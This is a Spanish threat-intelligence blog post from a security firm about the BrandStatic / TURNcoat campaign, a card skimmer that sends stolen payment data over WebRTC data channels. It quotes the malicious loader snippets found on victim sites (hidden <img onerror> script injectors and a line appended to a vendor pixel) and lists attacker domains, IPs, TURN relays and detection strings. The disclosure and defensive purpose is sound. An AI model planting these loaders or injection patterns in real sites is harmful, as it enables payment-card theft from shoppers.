---
title: "BrandStatic / TURNcoat: un kit de skimming por WebRTC, muchas vías de entrada"
slug: "brandstatic-webrtc-skimmer-campaign"
date: 2026-12-07
description: "Encontramos de forma independiente, en la página de pago de un cliente, el kit de skimming por WebRTC que InfoHawk notificó antes del Black Friday, y ya lo hemos rastreado hasta 302 sitios. Cómo WebRTC oculta el robo de tarjetas a las herramientas de seguridad, además de indicadores, cronología y qué revisar."
categories: ["threat-intel"]
tags: ["e-skimming", "magecart", "webrtc", "supply-chain", "threat-intel", "indicators"]
author: "PCI Oasis research"
ShowToc: true
TocOpen: true
cover:
  image: "images/social/brandstatic-es.png"
  alt: "Campaña de skimming por WebRTC BrandStatic / TURNcoat: inteligencia de amenazas de PCI Oasis"
  hidden: true
---
<div class="impact-counter" style="border:2px solid #c0392b;border-radius:8px;padding:1rem 1.25rem;margin:0 0 1.5rem;text-align:center">
<div style="font-size:3rem;font-weight:700;line-height:1;color:#c0392b">302</div>
<div style="font-size:1.1rem;font-weight:600;margin-top:.25rem">sitios afectados</div>
<div style="font-size:.9rem;margin-top:.5rem"><strong>171</strong> seguían cargando el skimmer en nuestro análisis del 16 de diciembre · <strong>9</strong> latentes · <strong>45</strong> ya limpios · <strong>59</strong> vistos solo en grabaciones de navegador, aún no en nuestro propio análisis · <strong>18</strong> inaccesibles o en revisión</div>
<div style="font-size:.8rem;opacity:.75;margin-top:.35rem">A 16 de diciembre de 2026 (14 de diciembre: 290; 8 de diciembre: 44 confirmados, 7 sospechosos). 118 sitios incluían el píxel del proveedor comprometido en noviembre y diciembre; los 11 que confirmamos están incluidos en la cifra anterior. No se cuentan los sitios que cargaron un script de proveedor comprometido sin ser objetivo.</div>
</div>

**Actualización, 16 de diciembre de 2026: 302 sitios.** Ya hemos encontrado el kit o su cargador en 302 sitios, frente a 290 el 14 de diciembre y 44 el 8 de diciembre. En nuestro análisis del 16 de diciembre, 171 seguían cargándolo y otros 9 aún contenían el código, aunque su servidor ya no respondía. 45 ya están limpios. 59 se han visto solo en grabaciones de navegador y aún no en nuestro propio análisis, y 18 estaban inaccesibles o en revisión. Ya hemos capturado 27 copias del código que roba las tarjetas en 18 sitios. Por otra parte, encontramos un cargador más reciente que lee su siguiente etapa de la blockchain Base en al menos 15 tiendas más; en teléfonos cargó un formulario de tarjeta falso que envía los datos a `employeecapture.com`. Aún no lo hemos vinculado a este kit, así que esas tiendas no se cuentan arriba. El resto de este artículo describe la campaña a 8 de diciembre.

**Corrección, 28 de diciembre de 2026: una lista de permitidos en `connect-src` no detiene todas las versiones.** Este artículo decía que una lista de permitidos en `connect-src` aplicada en las páginas de pago detiene el kit antes de que se abra WebRTC. Eso solo es cierto para las versiones que primero obtienen los datos de conexión por HTTPS (`/_cf/ice` y `/_cf/rel`). Muchos de los sitios que hemos encontrado desde entonces contienen una segunda variante que genera esos datos por sí misma y no hace **ninguna petición web** para establecer el canal de datos. Algunas versiones pasan por retransmisores TURN, varios de ellos en dominios registrados en mayo y junio de 2026. Otras se conectan directamente a una dirección IP por el puerto UDP 3479. Si agregó una lista de permitidos en `connect-src` a raíz de este artículo, consérvela, pero no dependa solo de ella. Hemos corregido el texto y agregado los [indicadores](#indicadores) y las [comprobaciones](#qué-revisar) de esta variante.

## Resumen

Llamamos a esta campaña **BrandStatic** por su huella más constante: el cargador se sirve desde buckets de Amazon S3 con el nombre de una marca objetivo, `<brand>-static`. La correspondencia no es de un bucket por sitio. Los sitios alcanzados a través de un proveedor compartido cargan el bucket de esa vía: los 11 sitios afectados por el píxel comprometido cargaban `lascanas-static`. Al kit en sí lo llamamos **TURNcoat**, por los servidores de retransmisión TURN tras los que oculta su tráfico; desde entonces ha dejado S3, así que nos referimos al conjunto como **BrandStatic / TURNcoat**.

El 27 de noviembre de 2026, InfoHawk informó de un skimmer de tarjetas que se ejecutó en las páginas de pago de cinco comercios minoristas la semana anterior al Black Friday: Lascana, Samsonite, American Tourister, Revolve y FWRD. Envía los datos robados a través de un canal de datos WebRTC en lugar de una solicitud web convencional. Los sitios afectados lo eliminaron el 24 y el 25 de noviembre.

**Encontramos este kit de forma independiente.** Nuestro propio rastreador registró el cargador en la página de pago de un cliente el 11 de noviembre de 2026, más de dos semanas antes de la publicación de InfoHawk, y nuestra investigación partió del caso de ese cliente, no de los indicadores de InfoHawk. A partir de él encontramos el mismo kit en más sitios, por más vías de entrada y durante un periodo más largo:

- **39 sitios más.** 11 se alcanzaron a través de un único píxel de marketing comprometido. 8 marcas de restaurantes lo tenían en el contenido de página almacenado en su portal de pedidos. Un servicio de suscripción lo tenía en sus propias páginas en sus 8 sitios por país, y una marca de suplementos lo tenía en el head de su página. Otros dos buckets de S3 usaban un nombre de archivo distinto y no pudimos determinar qué sitios los cargaban. Desde el 7 de diciembre hemos encontrado 11 más: en archivos de script propios de los comercios, en la configuración de formularios de donación y páginas de pago, en un píxel de referidos, en el script alojado de un proveedor de chat y en la página de inicio de un sitio de venta de boletos que seguía sirviendo el cargador el 8 de diciembre.
- **Entre 36 y 60 horas, aproximadamente, de compromiso del proveedor.** El píxel de Quorum se modificó entre el 22 y el 24 de noviembre. Todos los sitios que incluían el píxel en ese intervalo cargaron el cargador, no solo Lascana.
- **El cargador se oculta en el contenido, no en el código.** En al menos dos sitios era una etiqueta `<img onerror>` oculta almacenada en un campo de texto: una etiqueta de número de tarjeta y el contenido de página almacenado en un portal de pedidos de restaurantes. Cualquier página que muestre ese campo lo ejecuta. Una revisión de código o una comprobación de integridad de archivos del JavaScript propio del sitio no encuentra nada.
- **La infraestructura sigue activa.** A 7 de diciembre, el DNS comodín del servidor de comando sigue resolviendo a 134.122.208.181 (ya incluida en la lista de indicadores de Report URI) y a 134.122.208.174 (no publicada anteriormente).

## Lo que ya era público

El informe de InfoHawk (reproducido por varios medios) describía:

- los nombres de archivo del cargador `gtage.js` e `Insds.js`, servidos desde buckets de Amazon S3 con el nombre `<brand>-static`;
- el host de retransmisión `northbridgeads.com`, con las rutas `/_cf/ice` y `/_cf/rel`;
- el canal de datos WebRTC a través del relay TURN de Cloudflare;
- el ataque dirigido a páginas de pago con tamaño de móvil;
- tres vías de inyección: un píxel de Quorum modificado (Lascana), un ajuste editado del consentimiento de cookies de Seers (Samsonite y American Tourister) y un archivo en la propia CDN de Revolve (Revolve y FWRD).

Todo lo que sigue es nuevo o confirma esa información con pruebas de primera mano.

## Por qué WebRTC: la técnica de evasión

WebRTC (Web Real-Time Communication) es la tecnología del navegador detrás de las videollamadas, el uso compartido de pantalla y el chat en el navegador. Además de audio y video ofrece **canales de datos**: un conducto directo y cifrado entre el navegador y otro punto que puede transportar cualquier dato. Todos los navegadores modernos lo incluyen y muchos sitios legítimos lo usan.

BrandStatic / TURNcoat usa un canal de datos en lugar de una petición web normal, y eso es lo que lo hace difícil de ver:

- **No es una petición web.** La mayoría de las herramientas de detección de skimmers vigilan el tráfico HTTP: el registro de red del navegador, los registros del proxy y del WAF, los inventarios de scripts y peticiones. Los datos de tarjeta enviados por un canal de datos nunca aparecen como una petición HTTP al servidor de nadie.
- **Va cifrado de extremo a extremo** (DTLS) y normalmente viaja por UDP. Ni siquiera las herramientas de red que inspeccionan HTTPS pueden leerlo.
- **Pasa por retransmisores en infraestructura de confianza.** El kit obliga a que el tráfico pase por servidores de retransmisión TURN, incluidos los de Cloudflare, de modo que el destino parece un proveedor grande y legítimo.
- **No hay aviso.** Los navegadores piden permiso antes de usar la cámara, el micrófono o la pantalla, pero no antes de abrir un canal de datos. El comprador no ve nada.
- **La Content Security Policy no lo cubre de forma fiable.** `connect-src` regula fetch y XHR, no la conexión WebRTC en sí, y el soporte de los navegadores para una política WebRTC separada es limitado.
- **El código que roba llega por la misma vía.** El cargador de la página no contiene código de skimming. El operador lo envía por el canal de datos y el cargador lo ejecuta con `eval`, así que nunca existe como un archivo que se pueda analizar o del que se pueda calcular un hash.

En las versiones que describe este artículo, el punto débil es la preparación. Antes de abrir el canal de datos, hacen dos peticiones HTTPS normales para obtener las credenciales del retransmisor e intercambiar los datos de conexión (`/_cf/ice` y `/_cf/rel`). Esas peticiones son visibles para la monitorización del navegador. También aparecen en los informes de infracciones de CSP, pero solo si su política las bloquea y tiene los informes configurados, así que la ausencia de informes no las descarta. Una lista de permitidos en `connect-src` aplicada en las páginas de pago que no incluya el host del atacante las bloquea, de modo que WebRTC nunca arranca. **La variante sin peticiones se salta este paso** (vea la corrección del 28 de diciembre al inicio), así que `connect-src` no tiene nada que bloquear.

**Actualización, 8 de diciembre de 2026: tenemos el código que roba.** Capturamos el código que el operador envía por el canal de datos a los visitantes de un sitio activo. Espera a que el comprador pulse el botón para continuar del formulario de pago y entonces lee el nombre del titular, el número de tarjeta, la fecha de vencimiento, el CVV, el teléfono, el correo y la dirección de facturación. Descarta los números de tarjeta enmascarados o no válidos, cifra lo recopilado con la clave pública del operador y lo envía por el mismo canal de datos. Ninguna petición web transporta los datos de la tarjeta.

## Cómo lo encontramos

La página de pago de un cliente, servida por su propia aplicación ASP.NET, contenía esta etiqueta dentro de la etiqueta "Card Number", en sus ocho sitios por idioma:

```html
<img src=x style='display:none' onerror="(function(){try{if(window.__m){return}window.__m=1;
  var s=document.createElement('script');s.src='https://<brand>-static.s3.amazonaws.com/gtage.js';
  s.async=true;document.body.appendChild(s)}catch(e){}})()">
```

El patrón es una imagen rota y oculta cuyo manejador de errores inyecta un script, protegido para ejecutarse una sola vez, con un nombre de archivo que imita el `gtag.js` de Google. Cuando lo examinamos, AWS ya había deshabilitado el bucket (`AllAccessDisabled`). Después buscamos en los escaneos públicos de urlscan.io el nombre de archivo, el patrón de bucket, el dominio del servidor de comando y sus direcciones IP, y los hashes de la carga útil.

## Vías de entrada

| Vía | Sitios | Fechas observadas | Cargador |
|---|---|---|---|
| Píxel de proveedor modificado (`qscripts.s3.amazonaws.com/pscript.js`, Quorum) | 11: marcas de artículos para el hogar, colchones y ropa de cama, una empresa de servicios públicos, un concesionario de autocaravanas, suelos, odontología, limpieza y pequeñas tiendas | 23–24 nov | `lascanas-static/gtage.js` |
| Contenido de página almacenado en un portal de pedidos de restaurantes | 8 marcas de restaurantes | 30 nov – 7 dic | `<brand>-static/gtage.js`, mediante `<img onerror>` + `localStorage` + `eval` |
| Texto en la propia página del comercio generada en el servidor (etiqueta del número de tarjeta, ASP.NET) | 1 servicio de suscripción (8 sitios por país) | 11 nov – 6 dic en nuestros escaneos | `<brand>-static/gtage.js`, mediante `<img onerror>` |
| Etiqueta script en el head de la página (área "HTML head" del panel de administración de Magento 2, por su posición) | 1 marca de suplementos | 22 nov | `<brand>-static/gtage.js` (servido vacío: no inscrito) |
| Un script de marketing propio en la CDN del comercio (ya notificado) | Revolve / FWRD | 21 nov | `fwrd-static/gtage.js` |

**Desde el 7 de diciembre** las vías se han ampliado: código añadido a archivos de script propios de los comercios (una agencia de viajes, el sitio de pago de facturas de una clínica, una plataforma de donaciones), etiquetas del cargador en la configuración de formularios de donación y de una página de pago gubernamental, dos scripts de proveedores modificados en el propio almacenamiento del proveedor (un píxel de referidos y un widget de chat, que apuntaba a tres páginas de pago de comercios) y una etiqueta script en la plantilla de la página de inicio de un gran sitio de venta de boletos.

**Actualización, 15 de diciembre de 2026: entrega desde la blockchain.** El operador también guarda el skimmer en contratos inteligentes de la red de pruebas de BNB Smart Chain y lo carga en las páginas de las tiendas en tiempo de ejecución, una técnica conocida como EtherHiding. Así, la página de la tienda no menciona ningún dominio del atacante. Más detalles (en inglés): [Skimmers on the blockchain](/blog/posts/threat-intel/etherhiding-webrtc-skimmer/).

En otros dos buckets se escaneó un nombre de archivo anterior, `infoca.js`, el 20 y el 21 de noviembre. Ambos ya estaban bloqueados y ningún escaneo muestra qué páginas los cargaban. Sus nombres, al igual que dos de los subdominios del servidor de comando, sugieren otros objetivos, pero eso se basa únicamente en los nombres.

### El intervalo del proveedor

urlscan conserva los bytes de cada script que registra, por lo que pudimos fechar las versiones del píxel:

| Versión | Tamaño | SHA-256 (prefijo) | Observado |
|---|---|---|---|
| Limpia | 3,808 B | `e524521ead7a` | hasta el 22 nov 11:17 UTC |
| **Modificada** (una línea agregada al final) | 4,010 B | `ac234b0b1b6c` | **23 nov 04:47 – 24 nov 16:51 UTC** |
| Limpia | 3,809 B | `5a65040df44d` | desde el 24 nov 23:01 UTC |

La línea agregada:

```js
;(function(){try{var s=document.createElement("script");
  s.src="https://lascanas-static.s3.amazonaws.com/gtage.js";s.async=true;
  (document.head||document.documentElement).appendChild(s);}catch(e){}})();
```

En noviembre y diciembre, urlscan detectó 118 sitios que incluían este píxel. Cualquiera de ellos que sirviera páginas durante ese intervalo cargó el cargador, tanto si llegó a ejecutarse en su página de pago como si no. Si usa el píxel de Quorum, revise sus propios registros y grabaciones de sesión del 22 al 24 de noviembre.

### Contenido, no código

Dos de las inyecciones directas son el mismo truco en lugares distintos. En el sitio de la cadena de restaurantes, el portal de pedidos devolvía esto como contenido de página almacenado:

```json
"content": "<img src=x style='display:none' onerror=\"localStorage.x='var s=document.createElement(\\'script\\');s.src=\\'https://<brand>-static.s3.amazonaws.com/gtage.js\\';document.head.appendChild(s);window.__qa_<brand>=1;';eval(localStorage.x)\">"
```

La aplicación de una sola página mostraba ese campo como HTML. En el servicio de suscripción, la misma etiqueta estaba en el texto traducido de una etiqueta de formulario. Los archivos JavaScript de ninguno de los dos sitios cambiaron. Quien hizo esto podía escribir en un campo de contenido o de configuración. Desde fuera no podemos saber cómo. Una cuenta de administración o de integración, una clave de API, el back office de un proveedor o un fallo de la aplicación, como un control de acceso defectuoso o una inyección en el componente que almacena ese campo, dejarían el mismo rastro. Las víctimas usan tecnologías distintas (IIS/ASP.NET, una aplicación React en S3 y CloudFront, Magento detrás de Cloudflare, nginx), por lo que es poco probable que compartan una misma vulnerabilidad de servidor. Las cuentas comprometidas son un hilo común plausible, pero el acceso inicial no está confirmado hasta que los registros de auditoría de los propietarios de los sitios muestren qué cuenta o proceso escribió el campo.

## La carga útil

Recuperamos dos compilaciones de la carga útil (payload), de unos 41 KB cada una. Son compilaciones específicas por víctima de un mismo kit que se denomina a sí mismo `quickfetch` y expone la variable global `KghRtc`.

- **Por etapas y cifrada.** El cargador no contiene código de skimming. Su primera petición va a `<label>.northbridgeads.com` (`/_cf/ice`, bajo la base `/api/v1/connect`) y devuelve un "catálogo" cifrado con AES-GCM con una clave derivada mediante PBKDF2 y cotejado con un digest fijado en la compilación. El catálogo contiene credenciales del retransmisor (TURN) y un token de sesión, no código. El código de skimming es la segunda etapa: el operador lo envía por el canal de datos cuando se abre y el cargador lo ejecuta con `eval` (véase *Por qué WebRTC* más arriba). Una captura HTTP recupera el cargador y el tráfico cifrado de preparación, pero nunca el código de skimming.
- **Objetivos por víctima.** Cada compilación incluye una lista de hosts y rutas de página. Una compilación para comercio minorista solo se ejecuta en `/fw/PaymentOptions.jsp` y su equivalente móvil, y solo en pantallas estrechas o táctiles. La compilación para restaurantes se ejecuta en todos los dispositivos. Los sitios no inscritos reciben `{available:false}`, que es lo que contenía el `gtage.js` vacío de una de las víctimas.
- **Exfiltración por WebRTC.** `/_cf/ice` devuelve credenciales de relay (TURN) y `/_cf/rel` intercambia la oferta. Después, los datos salen por un canal de datos. La directiva CSP `connect-src` sí controla las dos solicitudes de arranque, por lo que una lista de permitidos estricta en las páginas de pago detiene *estas versiones* antes de que se abra WebRTC. La variante sin peticiones no hace ninguna de las dos, y nada en la CSP controla de forma fiable el propio canal de datos.

## Infraestructura

- `northbridgeads.com`: DNS en dnsowl.com (NameSilo). `*.northbridgeads.com` es un CNAME comodín a `qj9whquw.mkgji2sf.kunlun999.cc`.
- Ese host resuelve a **134.122.208.181** y **134.122.208.174**, todavía activas el 7 de diciembre.
- Subdominios del servidor de comando observados en escaneos públicos: `fwrd` y otros tres, cada uno con el nombre de su objetivo.
- Buckets de S3: `lascanas-static` y `fwrd-static` (ambos ya públicos), además de alrededor de una docena de buckets por víctima, cuyos nombres figuran en el feed de indicadores que hemos compartido con las partes afectadas. A 7 de diciembre, AWS ha deshabilitado la mayoría.

## Indicadores

```
Domains   northbridgeads.com, *.northbridgeads.com, kunlun999.cc
IPs       134.122.208.181, 134.122.208.174
URLs      https://<brand>-static.s3.amazonaws.com/gtage.js
          https://<brand>-static.s3.amazonaws.com/infoca.js
          https://<brand>-static.s3.amazonaws.com/Insds.js   (per InfoHawk)
Paths     /api/v1/connect, /_cf/ice, /_cf/rel
Strings   KghRtc, quickfetch, window.__m, window.__qa_*, localStorage.x
          <img src=x style='display:none' onerror=
SHA-256   ac234b0b1b6ceb6da6270b228685af4ec16a98d118a972b15402ca9e6fb99213  (modified pscript.js)
          b98c316780a5d813f89650ec469f457e7dbdb49d796e892c0f150df0eb380c1f  (payload build, restaurant)
          54611e8f821d2e8ef169ac360ae124e238b4025777eb7308e8bc48ddfa933702  (payload build, retail)
Agregado el 28 de diciembre de 2026: versiones que usan /_cf/ o comparten su alojamiento
Loaders   www.yovqem.com/js/bundle.min.js, www.zjxqav.com/js/gtage.js, www.qirxul.com,
          www.dovuwu.com/inc/gtage.js, www.jehowo.com/api/frontend/, www.qjvuxi.com, www.vzqxim.com
TURN      hgnklghtu.top, liveghotbfg.top, libgyjka.top
GTM       GTM-MS5MKSVL
Strings   A256GCM-PBKDF2-SHA256, rtc-signal-v1
Agregado el 28 de diciembre de 2026: variante sin peticiones
Loaders   r1l.me/js/g.js
TURN      cdn.infolservice.com:443, relay.datagoogle-cache.com:443, relay.backupper.pro:443,
          api.securesflare.com:443, api.cloudservicecon.com:443, 208.123.119.119:443
Direct    UDP 3479 to 31.77.57.74, 95.164.123.166, 208.123.119.119, 103.141.13.26
GTM       GTM-PPPBF3TJ
Strings   'RTC'+'Peer'+'Connec'+'tion'   'tu'+'rn:'   'ice-'+'ufrag'   'webrtc-'+'data'
          iceTransportPolicy:'relay'   __EOF__
```

## Qué revisar

1. **Busque en el HTML renderizado, no solo en el código fuente.** Busque en el HTML `onerror=` y `-static.s3.amazonaws.com`, incluido el texto que procede de un CMS, de archivos de traducción, de un gestor de etiquetas, de la configuración del banner de consentimiento y de las API de configuración de sus proveedores.
2. **Revise los intervalos de cambios de sus proveedores.** Si usa el píxel de Quorum, considere el periodo del 22 al 24 de noviembre como un intervalo de exposición y revíselo con su proveedor de pagos.
3. **Defina una lista de permitidos en `connect-src` en las páginas de pago, pero no dependa solo de ella.** Bloquea las peticiones de preparación de las versiones que usan `/_cf/` y la lectura que necesitan los [cargadores entregados desde la blockchain](/blog/posts/threat-intel/etherhiding-webrtc-skimmer/) (en inglés). No detiene la variante sin peticiones. Agregue `script-src` sin `'unsafe-inline'` para impedir los manejadores `onerror` y los cargadores en línea.
4. **Compare lo que sirve con lo que desplegó.** En muchas tiendas, el cargador está añadido al JavaScript de la propia tienda, por ejemplo en un archivo del tema o en una copia de una biblioteca de jQuery. Revise lo que realmente entregan su servidor y su CDN, no solo su repositorio.
5. **Vigile el uso de WebRTC en las páginas de pago.** Una página de pago casi nunca necesita `RTCPeerConnection`. Una monitorización que se ejecute en el navegador puede ver cuándo se crea una conexión. Los registros HTTP no pueden.
6. **Audite su gestor de etiquetas.** Busque contenedores que no sean suyos en la configuración de su plataforma o marca, y etiquetas HTML personalizadas que usted no haya escrito. En dos de las marcas de restaurantes mencionadas, el cargador volvió por esta vía después de que se limpiara el contenido de la página.
7. **Averigüe quién escribió el campo y, después, rote las credenciales.** Consulte el registro de auditoría o el historial del almacén de contenido para identificar la cuenta o el proceso que modificó por última vez el texto afectado. Rote las credenciales y active la MFA en todas las cuentas que puedan editar contenido de página, etiquetas o la configuración de etiquetas, no solo en las credenciales de despliegue de código. Si ninguna cuenta explica el cambio, busque un fallo de la aplicación en el componente que almacena ese contenido.
8. **Pruebe del mismo modo en que apunta el atacante.** Use un navegador con tamaño de teléfono y pantalla táctil en el paso de pago real. Los escaneos de escritorio de la página de inicio no detectan este kit.

## Créditos y divulgación

Encontramos BrandStatic / TURNcoat de forma independiente, mediante nuestra propia monitorización de la página de pago de un cliente; nuestro primer registro del cargador es del 11 de noviembre de 2026. InfoHawk fue el primero en informar públicamente de la campaña, el 27 de noviembre de 2026, con las cinco primeras víctimas, el host de retransmisión y la técnica WebRTC, y se lo reconocemos. El 7 de diciembre de 2026 notificamos a todas las demás partes que descubrimos y compartimos los indicadores con ellas.
